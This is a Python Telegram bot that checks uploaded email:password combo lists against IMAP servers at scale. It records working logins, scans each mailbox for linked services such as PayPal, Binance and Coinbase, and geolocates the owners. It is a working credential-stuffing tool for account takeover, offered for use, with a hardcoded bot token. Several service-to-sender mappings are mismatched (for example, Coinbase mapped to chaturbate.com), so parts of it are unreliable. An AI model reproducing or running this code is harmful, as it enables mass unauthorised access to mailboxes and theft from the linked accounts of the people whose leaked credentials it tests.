import os
import asyncio
import threading
import imaplib
import email
from email.header import decode_header
import ssl
import time
import sys
import socket
import re
import json
import logging
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib.request
import urllib.error

from dotenv import load_dotenv
from telegram import Update, Bot
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# Load environment variables from .env file
load_dotenv()

# Enable logging
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO
)
logger = logging.getLogger(__name__)


"""
Multi-Domain IMAP Checker Telegram Bot
"""

# Enable logging
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO
)
logger = logging.getLogger(__name__)

# Bot token
BOT_TOKEN = "8942219932:AAFPL4Tp1cxDU8RVvZpoQvgCR-_Vz87MVS0"

# Global state per chat
user_data = {}

# IMAP Server mappings with ports
IMAP_SERVERS = {
    "t-online.de": {"host": "imap.t-online.de", "port": 993, "ssl": True},
    "gmx.net": {"host": "imap.gmx.net", "port": 993, "ssl": True},
    "web.de": {"host": "imap.web.de", "port": 993, "ssl": True},
    "gmail.com": {"host": "imap.gmail.com", "port": 993, "ssl": True},
    "yahoo.com": {"host": "imap.mail.yahoo.com", "port": 993, "ssl": True},
    "outlook.com": {"host": "outlook.office365.com", "port": 993, "ssl": True},
    "hotmail.com": {"host": "outlook.office365.com", "port": 993, "ssl": True},
    "live.com": {"host": "outlook.office365.com", "port": 993, "ssl": True},
    "msn.com": {"host": "outlook.office365.com", "port": 993, "ssl": True},
    "icloud.com": {"host": "imap.mail.me.com", "port": 993, "ssl": True},
    "aol.com": {"host": "imap.aol.com", "port": 993, "ssl": True},
}

# Services to detect from inbox emails
SERVICES = {
    "Facebook": {"sender": "facebook.com", "file": "facebook_accounts.txt"},
    "Instagram": {"sender": "instagram.com", "file": "instagram_accounts.txt"},
    "TikTok": {"sender": "tiktok.com", "file": "tiktok_accounts.txt"},
    "Twitter": {"sender": "twitter.com", "file": "twitter_accounts.txt"},
    "LinkedIn": {"sender": "linkedin.com", "file": "linkedin_accounts.txt"},
    "Netflix": {"sender": "netflix.com", "file": "netflix_accounts.txt"},
    "Spotify": {"sender": "spotify.com", "file": "spotify_accounts.txt"},
    "Twitch": {"sender": "twitch.tv", "file": "twitch_accounts.txt"},
    "Amazon": {"sender": "amazon.com", "file": "amazon_accounts.txt"},
    "PayPal": {"sender": "paypal.com", "file": "paypal_accounts.txt"},
    "Binance": {"sender": "binance.com", "file": "binance_accounts.txt"},
    "Coinbase": {"sender": "chaturbate.com", "file": "coinbase_accounts.txt"},
    "Steam": {"sender": "opera.com", "file": "steam_accounts.txt"},
    "EpicGames": {"sender": "xhamsterlive.com", "file": "epicgames_accounts.txt"},
    "Roblox": {"sender": "camsoda.com", "file": "roblox_accounts.txt"},
    "Discord": {"sender": "huntington.com", "file": "discord_accounts.txt"},
    "Telegram": {"sender": "link.com", "file": "telegram_accounts.txt"},
    "WhatsApp": {"sender": "whatsapp.com", "file": "whatsapp_accounts.txt"},
    "Google": {"sender": "accounts.google.com", "file": "google_accounts.txt"},
    "Microsoft": {"sender": "accountprotection.microsoft.com", "file": "microsoft_accounts.txt"},
    "Apple": {"sender": "apple.com", "file": "apple_accounts.txt"},
    "GitHub": {"sender": "github.com", "file": "github_accounts.txt"},
    "Airbnb": {"sender": "airbnb.com", "file": "airbnb_accounts.txt"},
    "Uber": {"sender": "uber.com", "file": "uber_accounts.txt"},
    "OnlyFans": {"sender": "onlyfans.com", "file": "onlyfans_accounts.txt"},
    "Patreon": {"sender": "patreon.com", "file": "patreon_accounts.txt"},
    "Tinder": {"sender": "tinder.com", "file": "tinder_accounts.txt"},
    "Adobe": {"sender": "dmm.com", "file": "adobe_accounts.txt"},
    "NordVPN": {"sender": "nordvpn.com", "file": "nordvpn_accounts.txt"},
}

def extract_ips_from_headers(msg):
    """Extract IP addresses from email Received headers."""
    ips = set()
    received_headers = msg.get_all('Received', [])
    for received in received_headers:
        # Match IPs in brackets [X.X.X.X]
        found = re.findall(r'\[(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\]', received)
        for ip in found:
            # Skip private/local IPs
            if ip.startswith(('10.', '172.16.', '172.17.', '172.18.', '172.19.',
                             '172.20.', '172.21.', '172.22.', '172.23.', '172.24.',
                             '172.25.', '172.26.', '172.27.', '172.28.', '172.29.',
                             '172.30.', '172.31.', '192.168.', '127.', '0.')):
                continue
            ips.add(ip)
        # Match IPs after "from" or "by" 
        found2 = re.findall(r'\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b', received)
        for ip in found2:
            if ip.startswith(('10.', '172.', '192.168.', '127.', '0.')):
                continue
            ips.add(ip)
    return list(ips)


def geo_locate_ip(ip):
    """Get country from IP using ip-api.com (free, no key)."""
    try:
        url = f'http://ip-api.com/json/{ip}?fields=status,country,countryCode'
        req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
        with urllib.request.urlopen(req, timeout=5) as resp:
            data = json.loads(resp.read().decode())
            if data.get('status') == 'success':
                return data.get('country', 'Unknown'), data.get('countryCode', '')
    except:
        pass
    return 'Unknown', ''


def extract_country_via_imap(host, port, username, password, use_ssl=True):
    """Try to determine account country via IMAP."""
    try:
        if use_ssl:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            mail = imaplib.IMAP4_SSL(host, port, ssl_context=context, timeout=15)
        else:
            mail = imaplib.IMAP4(host, port, timeout=15)
            mail.starttls()
        mail.socket().settimeout(15)
        result, _ = mail.login(username, password)
        if result != 'OK':
            return 'Unknown'
        result, _ = mail.select('INBOX')
        if result != 'OK':
            mail.logout()
            return 'Unknown'
        # Fetch first (most recent) email headers
        result, data = mail.search(None, 'ALL')
        if result != 'OK' or not data[0]:
            mail.logout()
            return 'Unknown'
        email_ids = data[0].split()
        if not email_ids:
            mail.logout()
            return 'Unknown'
        latest_id = email_ids[-1]
        result, msg_data = mail.fetch(latest_id, '(BODY.PEEK[HEADER])')
        mail.logout()
        if result != 'OK' or not msg_data or not msg_data[0]:
            return 'Unknown'
        if isinstance(msg_data[0][1], bytes):
            msg = email.message_from_bytes(msg_data[0][1])
        else:
            return 'Unknown'
        # Extract IPs from Received headers
        ips = extract_ips_from_headers(msg)
        if ips:
            # Try each IP until we get a country
            for ip in ips[:3]:  # Try first 3 IPs
                country, code = geo_locate_ip(ip)
                if country != 'Unknown':
                    return f"{country} ({code})"
        return 'Unknown'
    except Exception:
        return 'Unknown'


def decode_mime_words(text):
    if text is None:
        return ""
    decoded_parts = decode_header(text)
    result = []
    for part, encoding in decoded_parts:
        if isinstance(part, bytes):
            if encoding:
                try:
                    result.append(part.decode(encoding))
                except:
                    result.append(part.decode('utf-8', errors='ignore'))
            else:
                result.append(part.decode('utf-8', errors='ignore'))
        else:
            result.append(part)
    return ''.join(result)

def get_imap_config(email_addr):
    domain = email_addr.lower().split('@')[-1]
    if domain in IMAP_SERVERS:
        return IMAP_SERVERS[domain]
    return {"host": f"imap.{domain}", "port": 993, "ssl": True}

def verify_imap_login(host, port, username, password, use_ssl=True):
    try:
        if use_ssl:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            mail = imaplib.IMAP4_SSL(host, port, ssl_context=context, timeout=10)
        else:
            mail = imaplib.IMAP4(host, port, timeout=10)
            mail.starttls()
        mail.socket().settimeout(10)
        result, message = mail.login(username, password)
        if result == 'OK':
            result, _ = mail.select('INBOX')
            if result == 'OK':
                mail.logout()
                return True, "Login successful"
            else:
                return False, "Cannot access mailbox"
        else:
            return False, f"Login failed"
    except Exception as e:
        return False, str(e)[:50]

def extract_linked_services(host, port, username, password, use_ssl=True):
    linked_services = []
    try:
        if use_ssl:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            mail = imaplib.IMAP4_SSL(host, port, ssl_context=context, timeout=15)
        else:
            mail = imaplib.IMAP4(host, port, timeout=15)
            mail.starttls()
        mail.socket().settimeout(15)
        result, _ = mail.login(username, password)
        if result != 'OK':
            return []
        result, _ = mail.select('INBOX')
        if result != 'OK':
            mail.logout()
            return []
        result, data = mail.search(None, 'ALL')
        if result != 'OK':
            mail.logout()
            return []
        email_ids = data[0].split()
        services_found = set()
        # Check last 50 emails only for speed
        batch = email_ids[-50:] if len(email_ids) > 50 else email_ids
        for e_id in batch:
            try:
                result, msg_data = mail.fetch(e_id, '(BODY.PEEK[HEADER])')
                if result != 'OK' or not msg_data or not msg_data[0]:
                    continue
                if isinstance(msg_data[0][1], bytes):
                    msg = email.message_from_bytes(msg_data[0][1])
                else:
                    continue
                sender = msg.get('From', '')
                if not sender:
                    continue
                sender = decode_mime_words(sender).lower()
                for service_name, service_info in SERVICES.items():
                    if service_info["sender"] in sender:
                        services_found.add(service_name)
            except Exception:
                continue
        mail.logout()
        return list(services_found)
    except Exception:
        return []

def check_account(email_addr, password):
    try:
        imap_config = get_imap_config(email_addr)
        host = imap_config["host"]
        port = imap_config["port"]
        use_ssl = imap_config.get("ssl", True)
        is_valid, message = verify_imap_login(host, port, email_addr, password, use_ssl)
        if not is_valid:
            return False, [], host, port, use_ssl, message, 'Unknown'
        linked_services = extract_linked_services(host, port, email_addr, password, use_ssl)
        country = extract_country_via_imap(host, port, email_addr, password, use_ssl)
        return True, linked_services, host, port, use_ssl, "Valid account", country
    except Exception as e:
        return False, [], "unknown", 0, False, f"Error: {str(e)[:50]}", 'Unknown'

def load_combos(filepath):
    combos = []
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                delimiters = [":", ";", "|"]
                for delim in delimiters:
                    if delim in line:
                        parts = line.split(delim, 1)
                        if len(parts) == 2:
                            email_addr = parts[0].strip()
                            password = parts[1].strip()
                            if "@" in email_addr and "." in email_addr and password:
                                combos.append((email_addr, password))
                                break
    except Exception as e:
        raise Exception(f"Error reading file: {e}")
    return combos

# Thread-safe stats
stats_by_chat = {}
stats_lock = threading.Lock()


def format_status_message(stats, thread_count=None):
    with stats_lock:
        checked = stats["checked"]
        total = stats["total"]
        hits = stats["hits"]
        bad = stats["bad"]
        start_time = stats["start_time"]
    elapsed = time.time() - start_time
    cpm_checked = int((checked / elapsed) * 60) if elapsed > 0 else 0
    pct = (checked / total * 100) if total > 0 else 0
    message = (
        f"[Checking...]\n"
        f"Checked: {checked}/{total}\n"
        f"Progress: {pct:.1f}%\n"
        f"Hits: {hits}\n"
        f"Bad: {bad}\n"
        f"CPM (Checks): {cpm_checked}"
    )
    if thread_count is not None:
        message += f"\nThreads: {thread_count}"
    return message


async def status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    message = update.effective_message
    if not message:
        return

    chat_id = update.effective_chat.id
    session = user_data.get(chat_id, {})

    if session.get("running"):
        stats = stats_by_chat.get(chat_id)
        if stats:
            text = format_status_message(stats, session.get("thread_count"))
        else:
            text = "No stats available for the current check."
    elif session.get("awaiting_threads"):
        combos = session.get("combos", [])
        text = (
            f"[Waiting for thread count]\n"
            f"Loaded: {len(combos)} combos\n"
            f"Send a number between 1 and 300 to start."
        )
    else:
        text = "No check is currently running."

    await message.reply_text(text)


async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.effective_message.reply_text(
        "IMAP Checker Bot\n\n"
        "Send me a .txt file with email:password combos and I'll check them via IMAP.\n"
        "Commands:\n"
        "/start - Show this message\n"
        "/status - Show current check progress\n"
        "/cancel - Cancel current check"
    )

async def cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if chat_id in user_data and user_data[chat_id].get("running"):
        user_data[chat_id]["cancel"] = True
        await update.message.reply_text("Cancelling...")
    else:
        await update.message.reply_text("No check is currently running.")

async def handle_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if chat_id in user_data and user_data[chat_id].get("running"):
        await update.message.reply_text("A check is already running! Use /cancel first or wait.")
        return
    
    file = await update.message.document.get_file()
    file_path = f"combo_{chat_id}.txt"
    await file.download_to_drive(file_path)
    
    try:
        combos = load_combos(file_path)
    except Exception as e:
        await update.message.reply_text(f"Error: {e}")
        return
    
    if not combos:
        await update.message.reply_text("No valid combos found! Format: email:password per line.")
        return
    
    await update.message.reply_text(
        f"Loaded {len(combos)} combos.\n"
        f"Send me the number of threads (1-300, default 30):"
    )
    
    user_data[chat_id] = {"combos": combos, "file_path": file_path, "awaiting_threads": True}

async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    text = update.message.text.strip()
    
    if chat_id not in user_data or not user_data[chat_id].get("awaiting_threads"):
        await update.message.reply_text("Send a .txt combo file to start!")
        return
    
    try:
        thread_count = int(text)
        if thread_count < 1 or thread_count > 300:
            raise ValueError
    except ValueError:
        await update.message.reply_text("Please enter a number between 1 and 300.")
        return
    
    user_data[chat_id]["awaiting_threads"] = False
    user_data[chat_id]["running"] = True
    user_data[chat_id]["cancel"] = False
    user_data[chat_id]["thread_count"] = thread_count
    
    combos = user_data[chat_id]["combos"]
    total = len(combos)
    run_id = datetime.now().strftime("%Y%m%d_%H%M%S")
    hits_file = f"hits_{run_id}.txt"
    services_file = f"services_found_{run_id}.txt"
    user_data[chat_id]["hits_file"] = hits_file
    user_data[chat_id]["services_file"] = services_file
    
    progress_msg = await update.message.reply_text(f"Starting check on {total} accounts with {thread_count} threads...")
    
    global stats_by_chat
    stats = {"checked": 0, "hits": 0, "bad": 0, "total": total, "start_time": time.time()}
    stats_by_chat[chat_id] = stats
    loop = asyncio.get_running_loop()

    # Run in thread pool executor since IMAP is blocking
    def process_worker(combo):
        email_addr, password = combo
        is_valid, linked_services, host, port, use_ssl, message, country = check_account(email_addr, password)

        with stats_lock:
            stats["checked"] += 1
            if is_valid:
                stats["hits"] += 1
            else:
                stats["bad"] += 1

        if is_valid:
            imap_info = f"{host}:{port}:SSL" if use_ssl else f"{host}:{port}"
            with open(hits_file, "a", encoding="utf-8") as f:
                f.write(f"{email_addr}:{password} | IMAP: {imap_info} | Country: {country}")
                if linked_services:
                    f.write(f" | Services: {', '.join(sorted(linked_services))}")
                f.write("\n")
            if linked_services:
                with open(services_file, "a", encoding="utf-8") as f:
                    f.write(f"{email_addr}:{password} | Country: {country} | {', '.join(sorted(linked_services))}\n")

        return email_addr, is_valid, linked_services, host, country

    def run_check():
        hits_data = []
        with ThreadPoolExecutor(max_workers=thread_count) as executor:
            futures = {executor.submit(process_worker, combo): combo for combo in combos}
            for i, future in enumerate(as_completed(futures)):
                if user_data[chat_id].get("cancel"):
                    break
                try:
                    result = future.result(timeout=60)
                    if result and result[1]:
                        hits_data.append(result)
                except Exception:
                    with stats_lock:
                        stats["bad"] += 1
                        stats["checked"] += 1

                # Update progress periodically
                if i % 20 == 0 or i == total - 1:
                    try:
                        asyncio.run_coroutine_threadsafe(
                            context.bot.edit_message_text(
                                chat_id=chat_id,
                                message_id=progress_msg.message_id,
                                text=format_status_message(stats, thread_count),
                            ),
                            loop,
                        ).result(timeout=5)
                    except Exception:
                        pass
        return hits_data

    hits_data = await loop.run_in_executor(None, run_check)
    
    # Send final results
    elapsed = time.time() - stats["start_time"]
    
    await context.bot.edit_message_text(
        chat_id=chat_id,
        message_id=progress_msg.message_id,
        text=(
            f"✅ Check Complete!\n\n"
            f"📊 Final Results:\n"
            f"Hits: {stats['hits']}\n"
            f"Bad: {stats['bad']}\n"
            f"Total: {total}\n"
            f"Time: {elapsed:.1f}s\n"
            f"CPM: {int(stats['hits']/(elapsed/60)) if elapsed > 0 else 0}"
        )
    )
    
    # Send hits file
    if stats["hits"] > 0 and os.path.exists(hits_file):
        await update.message.reply_document(
            document=open(hits_file, "rb"),
            caption=f"Hits: {stats['hits']} (with IMAP, Country & Services)\nFile: {hits_file}"
        )
    
    # Send services breakdown
    if os.path.exists(services_file):
        with open(services_file, "r", encoding="utf-8") as f:
            lines = f.readlines()
        service_count = {}
        country_count = {}
        for line in lines:
            parts = line.split("|")
            # Extract country
            for p in parts:
                p = p.strip()
                if p.startswith("Country:"):
                    c = p.replace("Country:", "").strip()
                    if c and c != "Unknown":
                        country_count[c] = country_count.get(c, 0) + 1
            # Extract services
            if len(parts) >= 3:
                services_part = parts[-1].strip()
                for s in services_part.split(","):
                    s = s.strip()
                    if s:
                        service_count[s] = service_count.get(s, 0) + 1
        # Country breakdown
        if country_count:
            breakdown = "\n".join([f"🌍 {c}: {n}" for c, n in sorted(country_count.items(), key=lambda x: -x[1])])
            await update.message.reply_text(f"Countries Breakdown:\n\n{breakdown}")
        # Service breakdown
        if service_count:
            breakdown = "\n".join([f"📱 {s}: {n}" for s, n in sorted(service_count.items(), key=lambda x: -x[1])])
            await update.message.reply_text(f"Services Breakdown:\n\n{breakdown}")
        
        await update.message.reply_document(
            document=open(services_file, "rb"),
            caption=f"Accounts with detected services\nFile: {services_file}"
        )
    
    if stats["hits"] == 0:
        await update.message.reply_text("No valid hits found.")
    
    user_data[chat_id]["running"] = False
    if os.path.exists(user_data[chat_id]["file_path"]):
        os.remove(user_data[chat_id]["file_path"])

async def error_handler(update, context):
    logger.error(f"Update {update} caused error {context.error}")

def main():
    app = Application.builder().token(BOT_TOKEN).concurrent_updates(True).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("status", status))
    app.add_handler(CommandHandler("cancel", cancel))
    app.add_handler(MessageHandler(filters.Document.FileExtension("txt"), handle_file))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_error_handler(error_handler)
    
    print("IMAP Checker Bot is running! Press Shakir to stop.")
    app.run_polling()

if __name__ == "__main__":
    main()
